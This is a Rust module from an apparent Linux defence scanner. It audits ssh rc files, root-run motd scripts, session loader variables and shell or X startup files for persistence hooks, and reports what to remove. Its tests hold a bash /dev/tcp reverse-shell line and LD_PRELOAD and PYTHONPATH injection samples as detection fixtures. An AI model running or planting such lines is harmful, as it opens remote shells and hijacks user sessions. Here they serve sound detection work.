//! Login hooks outside the bash and zsh dotfiles.
//!
//! `startup_scripts` covers the files bash and zsh source. A login runs more
//! than that, and each of these fires without a cron entry or a unit file:
//!
//! - `~/.ssh/rc` and `/etc/ssh/sshrc`: run by sshd on every ssh login. Absent
//!   on a stock install.
//! - `/etc/update-motd.d`: run **as root** by `pam_motd` on every login.
//! - `environment.d` files: set variables for every user session, so an
//!   `LD_PRELOAD` there loads a library into everything the user starts.
//! - `~/.ssh/environment`: the same, for ssh sessions when sshd allows it.
//! - fish and X session startup files: sourced like `.bashrc`.
//!
//! Read-only. The operator decides; findings say what to remove.

use std::path::{Path, PathBuf};

use crate::core::pkg::PkgVerifier;
use crate::core::scan::{effective_line, has_strong_reason, read_text_file, suspicious_matches};
use crate::core::{Action, DefenderContext, Finding, Result, Severity, Verdict, collect_accounts};

/// System-wide script sshd runs on login when the user has no `~/.ssh/rc`.
const SYSTEM_SSHRC: &str = "/etc/ssh/sshrc";
/// Scripts `pam_motd` runs as root at every login.
const MOTD_DIR: &str = "/etc/update-motd.d";
/// System `environment.d` directories read by the systemd user manager.
const SYSTEM_ENV_DIRS: &[&str] = &["/etc/environment.d", "/usr/local/lib/environment.d"];
/// System fish startup files and drop-in directory.
const SYSTEM_FISH: &[&str] = &["/etc/fish/config.fish", "/etc/fish/conf.d"];
/// Per-user files and directories, relative to the home directory, that run
/// as shell code.
const USER_SCRIPTS: &[&str] = &[
    ".config/fish/config.fish",
    ".config/fish/conf.d",
    ".xprofile",
    ".xsessionrc",
    ".xinitrc",
];
/// Variables that change what the dynamic loader or an interpreter loads.
const LOADER_VARS: &[&str] = &[
    "LD_PRELOAD",
    "LD_LIBRARY_PATH",
    "LD_AUDIT",
    "PYTHONPATH",
    "PYTHONSTARTUP",
    "PERL5LIB",
    "PERL5OPT",
    "RUBYOPT",
    "NODE_OPTIONS",
    "BASH_ENV",
    "ENV",
];

/// What kind of hook a finding is about.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Kind {
    /// `~/.ssh/rc` or `/etc/ssh/sshrc`.
    SshRc,
    /// An unpackaged `/etc/update-motd.d` script.
    Motd,
    /// A loader or interpreter variable set for every session.
    SessionEnv,
    /// A dangerous line in a fish or X session startup file.
    ShellLine,
}

/// One reportable login hook.
#[derive(Debug)]
pub struct Hit {
    /// Which hook this is.
    pub kind: Kind,
    /// File the hook lives in.
    pub path: PathBuf,
    /// The lines that matter.
    pub lines: Vec<String>,
    /// Why it was flagged, if the content itself looks dangerous.
    pub reasons: Vec<&'static str>,
}

/// Report login hooks that run code or alter what every session loads.
pub fn run(ctx: &DefenderContext) -> Result {
    // Trust a file only when it is exactly what its package installed: a line
    // appended to a stock update-motd.d script is still package-owned.
    let verifier = PkgVerifier::new();
    let homes: Vec<PathBuf> = collect_accounts()?
        .into_iter()
        .filter(|a| a.can_log_in())
        .map(|a| a.home)
        .collect();

    let mut hits = Vec::new();

    // ssh rc files: any content at all is unusual.
    let mut rc_files = vec![PathBuf::from(SYSTEM_SSHRC)];
    rc_files.extend(homes.iter().map(|h| h.join(".ssh/rc")));
    for path in rc_files {
        if let Some(text) = read_text_file(&path) {
            hits.extend(ssh_rc_hit(&path, &text, verifier.is_pristine(&path)));
        }
    }

    // update-motd.d scripts run as root on every login: report any a package
    // did not install, or that changed since it did.
    let motd = files_in(Path::new(MOTD_DIR));
    verifier.prime(&motd);
    for path in motd {
        if verifier.is_pristine(&path) {
            continue;
        }
        let text = read_text_file(&path).unwrap_or_default();
        let mut reasons = suspicious_matches(&text);
        if verifier.owner(&path).is_some() {
            reasons.push("changed since its package installed it");
        }
        hits.push(Hit {
            kind: Kind::Motd,
            lines: text
                .lines()
                .filter_map(effective_line)
                .map(str::to_string)
                .collect(),
            reasons,
            path,
        });
    }

    // Session environment: environment.d and ~/.ssh/environment.
    let mut env_files: Vec<PathBuf> = SYSTEM_ENV_DIRS
        .iter()
        .flat_map(|d| files_in(Path::new(d)))
        .collect();
    for home in &homes {
        env_files.extend(files_in(&home.join(".config/environment.d")));
        env_files.push(home.join(".ssh/environment"));
    }
    for path in env_files {
        if let Some(text) = read_text_file(&path) {
            let lines = loader_assignments(&text);
            if !lines.is_empty() {
                hits.push(Hit {
                    kind: Kind::SessionEnv,
                    path,
                    lines,
                    reasons: Vec::new(),
                });
            }
        }
    }

    // fish and X session scripts: only lines that look dangerous.
    let mut scripts: Vec<PathBuf> = Vec::new();
    for entry in SYSTEM_FISH {
        scripts.extend(files_or_self(Path::new(entry)));
    }
    for home in &homes {
        for rel in USER_SCRIPTS {
            scripts.extend(files_or_self(&home.join(rel)));
        }
    }
    for path in scripts {
        if let Some(text) = read_text_file(&path) {
            hits.extend(dangerous_lines(&path, &text));
        }
    }

    for hit in &hits {
        report(ctx, hit);
    }
    ctx.log_msg(&format!("[✓] Login hook audit: {} finding(s)", hits.len()));
    Ok(())
}

/// Regular files directly inside `dir`, sorted. Missing directories are empty.
fn files_in(dir: &Path) -> Vec<PathBuf> {
    let mut files: Vec<PathBuf> = std::fs::read_dir(dir)
        .into_iter()
        .flatten()
        .flatten()
        .map(|e| e.path())
        .filter(|p| p.is_file())
        .collect();
    files.sort();
    files
}

/// `path` itself if it is a file, its files if it is a directory.
fn files_or_self(path: &Path) -> Vec<PathBuf> {
    if path.is_dir() {
        files_in(path)
    } else if path.is_file() {
        vec![path.to_path_buf()]
    } else {
        Vec::new()
    }
}

/// An ssh rc file with commands in it. A file still exactly as its package
/// installed it is reported only when its content looks dangerous (a distro
/// may ship an `sshrc`); a modified one is treated like any other.
pub fn ssh_rc_hit(path: &Path, text: &str, pristine: bool) -> Option<Hit> {
    let lines: Vec<String> = text
        .lines()
        .filter_map(effective_line)
        .map(str::to_string)
        .collect();
    let reasons = suspicious_matches(text);
    if lines.is_empty() || (pristine && reasons.is_empty()) {
        return None;
    }
    Some(Hit {
        kind: Kind::SshRc,
        path: path.to_path_buf(),
        lines,
        reasons,
    })
}

/// Lines that set a loader or interpreter variable (`LD_PRELOAD`,
/// `PYTHONPATH`, ...) in `KEY=value` form, with or without `export`.
pub fn loader_assignments(text: &str) -> Vec<String> {
    text.lines()
        .filter_map(effective_line)
        .filter(|l| {
            let l = l.strip_prefix("export ").unwrap_or(l).trim_start();
            l.split_once('=')
                .is_some_and(|(k, _)| LOADER_VARS.contains(&k.trim()))
        })
        .map(str::to_string)
        .collect()
}

/// One hit per line of a sourced script that matches a strong danger pattern.
pub fn dangerous_lines(path: &Path, text: &str) -> Vec<Hit> {
    text.lines()
        .filter_map(effective_line)
        .filter_map(|line| {
            let reasons = suspicious_matches(line);
            has_strong_reason(&reasons).then(|| Hit {
                kind: Kind::ShellLine,
                path: path.to_path_buf(),
                lines: vec![line.to_string()],
                reasons,
            })
        })
        .collect()
}

/// Severity, summary and advice for one hit.
fn describe(hit: &Hit) -> (Severity, String, &'static str) {
    let dangerous = !hit.reasons.is_empty();
    match hit.kind {
        Kind::SshRc => (
            if dangerous {
                Severity::Critical
            } else {
                Severity::High
            },
            format!("ssh login script {}", hit.path.display()),
            "sshd runs this on every ssh login. Stock installs have none. Remove it \
             unless you put it there.",
        ),
        Kind::Motd => (
            if dangerous {
                Severity::Critical
            } else {
                Severity::High
            },
            format!("Unpackaged motd script {}", hit.path.display()),
            "pam_motd runs every script in update-motd.d as root at each login. No \
             package installed this one. Remove it unless you put it there.",
        ),
        Kind::SessionEnv => (
            Severity::High,
            format!("Session sets loader variables in {}", hit.path.display()),
            "These variables change which libraries or modules every program in the \
             session loads. Remove the lines unless you set them.",
        ),
        Kind::ShellLine => (
            Severity::High,
            format!("Dangerous line in {}", hit.path.display()),
            "This file is sourced at login. Remove the flagged line.",
        ),
    }
}

/// Emit one finding.
fn report(ctx: &DefenderContext, hit: &Hit) {
    let (severity, summary, advice) = describe(hit);
    for line in &hit.lines {
        ctx.log_evidence_line(&hit.path.display().to_string(), line);
    }
    let reasons = if hit.reasons.is_empty() {
        "none".to_string()
    } else {
        hit.reasons.join(", ")
    };
    ctx.emit(
        Finding::new(
            severity,
            "login_hooks",
            summary,
            format!(
                "File: {}\nPatterns: {}\nLines:\n{}",
                hit.path.display(),
                reasons,
                hit.lines.join("\n")
            ),
        )
        .with_path(hit.path.clone())
        .with_context("patterns", reasons)
        .with_context("lines", hit.lines.join("\n"))
        .with_verdict(Verdict::Investigate, advice)
        .with_action(Action::Manual(format!(
            "review and clean {}",
            hit.path.display()
        ))),
    );
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn an_empty_ssh_rc_is_not_reported() {
        assert!(ssh_rc_hit(Path::new("/root/.ssh/rc"), "# nothing\n\n", false).is_none());
    }

    #[test]
    fn any_command_in_a_user_ssh_rc_is_reported() {
        let hit = ssh_rc_hit(Path::new("/root/.ssh/rc"), "xauth add foo\n", false).unwrap();
        assert_eq!(hit.lines, vec!["xauth add foo"]);
        assert!(hit.reasons.is_empty());
    }

    #[test]
    fn a_packaged_sshrc_is_reported_only_when_dangerous() {
        let path = Path::new(SYSTEM_SSHRC);
        assert!(ssh_rc_hit(path, "xauth add foo\n", true).is_none());
        let shell = "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n";
        assert!(ssh_rc_hit(path, shell, true).is_some());
    }

    #[test]
    fn loader_assignments_are_found_in_both_forms() {
        let text = "LANG=C\nLD_PRELOAD=/tmp/x.so\nexport PYTHONPATH=/dev/shm\n# LD_PRELOAD=/no\n";
        assert_eq!(
            loader_assignments(text),
            vec!["LD_PRELOAD=/tmp/x.so", "export PYTHONPATH=/dev/shm"]
        );
    }

    #[test]
    fn a_similar_variable_name_is_not_a_loader_assignment() {
        assert!(loader_assignments("MY_LD_PRELOAD=x\nENVIRONMENT=prod\n").is_empty());
    }

    #[test]
    fn only_strongly_dangerous_lines_are_reported() {
        let text = "set -gx EDITOR vim\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n";
        let hits = dangerous_lines(Path::new("/etc/fish/config.fish"), text);
        assert_eq!(hits.len(), 1);
        assert!(hits[0].lines[0].contains("/dev/tcp"));
    }
}
